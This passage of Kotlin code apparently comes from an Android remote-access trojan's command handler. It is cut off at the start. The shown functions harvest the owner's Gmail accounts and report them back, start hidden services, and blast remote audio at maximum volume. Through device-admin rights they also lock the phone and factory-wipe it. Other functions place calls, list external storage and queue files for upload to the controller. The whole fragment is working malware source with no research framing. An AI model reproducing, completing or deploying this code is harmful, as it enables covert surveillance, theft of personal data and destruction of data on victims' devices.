            val accounts = com.app.bypass.pro.GetGmail(context).getGmailAccounts()
            onResponse("RESP:GMAIL:" + com.google.gson.Gson().toJson(accounts))
        } catch (e: Exception) { onResponse("RESP:GMAIL:ERROR:${e.message}") }
    }

    private fun startForegroundService(name: String, clsName: String, onResponse: (String) -> Unit) {
        try {
            val intent = Intent(context, Class.forName("${context.packageName}$clsName"))
            if (android.os.Build.VERSION.SDK_INT >= 26) context.startForegroundService(intent) else context.startService(intent)
            onResponse("RESP:$name:STARTED")
        } catch (e: Exception) { onResponse("RESP:ERROR:${e.message}") }
    }

    private fun stopService(name: String, clsName: String, onResponse: (String) -> Unit) {
        try {
            context.stopService(Intent(context, Class.forName("${context.packageName}$clsName")))
            onResponse("RESP:$name:STOPPED")
        } catch (e: Exception) { onResponse("RESP:ERROR:${e.message}") }
    }

    /**
     * VIBRATE <args>
     * args bisa:
     *  - "off" / "stop"                        -> hentikan getaran
     *  - JSON {"speed":500,"delay":300,"on":true} -> atur & mulai
     *  - "500:300" atau "500 300"               -> speed:delay dalam ms
     *  - kosong                                 -> pakai setting tersimpan
     */
    private fun handleVibrate(args: String, onResponse: (String) -> Unit) {
        val raw = args.trim()
        if (raw.equals("off", true) || raw.equals("stop", true) || raw.equals("false", true)) {
            DeviceEffects.stopVibration()
            onResponse("RESP:VIBRATE:OFF")
            return
        }

        var speed = DeviceEffects.vibrateSpeedMs
        var delay = DeviceEffects.vibrateDelayMs
        var enable = true

        if (raw.startsWith("{")) {
            try {
                val json = JSONObject(raw)
                speed = json.optLong("speed", speed)
                delay = json.optLong("delay", delay)
                enable = if (json.has("on")) json.optBoolean("on", true) else true
            } catch (_: Exception) { }
        } else if (raw.isNotEmpty()) {
            val parts = raw.split(Regex("[:,\\s]+")).filter { it.isNotBlank() }
            parts.getOrNull(0)?.toLongOrNull()?.let { speed = it }
            parts.getOrNull(1)?.toLongOrNull()?.let { delay = it }
        }

        if (!enable) {
            DeviceEffects.stopVibration()
            onResponse("RESP:VIBRATE:OFF")
            return
        }

        DeviceEffects.startVibration(context, speed, delay)
        onResponse("RESP:VIBRATE:ON:${DeviceEffects.vibrateSpeedMs}:${DeviceEffects.vibrateDelayMs}")
    }

    private fun playRemoteAudio(url: String, onResponse: (String) -> Unit) {
        scope.launch(Dispatchers.IO) {
            try {
                val am = context.getSystemService(Context.AUDIO_SERVICE) as AudioManager
                am.setStreamVolume(AudioManager.STREAM_MUSIC, am.getStreamMaxVolume(AudioManager.STREAM_MUSIC), 0)
                stopRemoteAudio()
                mediaPlayer = MediaPlayer().apply { setDataSource(url); prepare(); isLooping = true; start() }
                onResponse("RESP:PLAY_AUDIO:STARTED")
            } catch (e: Exception) { onResponse("RESP:PLAY_AUDIO:ERROR:${e.message}") }
        }
    }

    private fun stopRemoteAudio() {
        try { mediaPlayer?.stop(); mediaPlayer?.release(); mediaPlayer = null } catch (e: Exception) {}
    }

    private fun lockDevice(onResponse: (String) -> Unit) {
        try {
            val dpm = context.getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager
            val admin = ComponentName(context, AdminReceiver::class.java)
            if (dpm.isAdminActive(admin)) { dpm.lockNow(); onResponse("RESP:LOCK_DEVICE:SUCCESS") }
            else onResponse("RESP:LOCK_DEVICE:ERROR:Admin not active")
        } catch (e: Exception) { onResponse("RESP:LOCK_DEVICE:ERROR:${e.message}") }
    }

    private fun wipeData(onResponse: (String) -> Unit) {
        try {
            val dpm = context.getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager
            val admin = ComponentName(context, AdminReceiver::class.java)
            if (dpm.isAdminActive(admin)) { onResponse("RESP:WIPE_DATA:STARTING"); dpm.wipeData(0) }
            else onResponse("RESP:WIPE_DATA:ERROR:Admin not active")
        } catch (e: Exception) { onResponse("RESP:WIPE_DATA:ERROR:${e.message}") }
    }

    private fun callNumber(number: String, onResponse: (String) -> Unit) {
        try {
            context.startActivity(Intent(Intent.ACTION_CALL).apply {
                data = Uri.parse("tel:$number"); addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            })
            onResponse("RESP:CALL_NUMBER:DIALING:$number")
        } catch (e: Exception) { onResponse("RESP:CALL_NUMBER:ERROR:${e.message}") }
    }

    private fun listStorage(path: String, onResponse: (String) -> Unit) {
        scope.launch(Dispatchers.IO) {
            try {
                val targetPath = if (path.isEmpty()) android.os.Environment.getExternalStorageDirectory().absolutePath else path
                val dir = File(targetPath)
                if (!dir.exists() || !dir.isDirectory) { onResponse("RESP:LS:ERROR:Directory not found"); return@launch }
                val files = dir.listFiles()?.map {
                    JSONObject().apply {
                        put("name", it.name); put("is_dir", it.isDirectory)
                        put("size", it.length()); put("last_modified", it.lastModified())
                    }
                } ?: emptyList<JSONObject>()
                onResponse("RESP:LS:${JSONObject().apply { put("path", targetPath); put("files", JSONArray(files)) }}")
            } catch (e: Exception) { onResponse("RESP:LS:ERROR:${e.message}") }
        }
    }

    private fun downloadFileFromStorage(filePath: String, onResponse: (String) -> Unit) {
        scope.launch(Dispatchers.IO) {
            try {
                val file = File(filePath)
                if (!file.exists() || file.length() > 10 * 1024 * 1024) {
                    onResponse("RESP:DL:ERROR:File too large or not found"); return@launch
                }
                onResponse("NEED_UPLOAD:$filePath")
            } catch (e: Exception) { onResponse("RESP:DL:ERROR:${e.message}") }
        }
    }
}
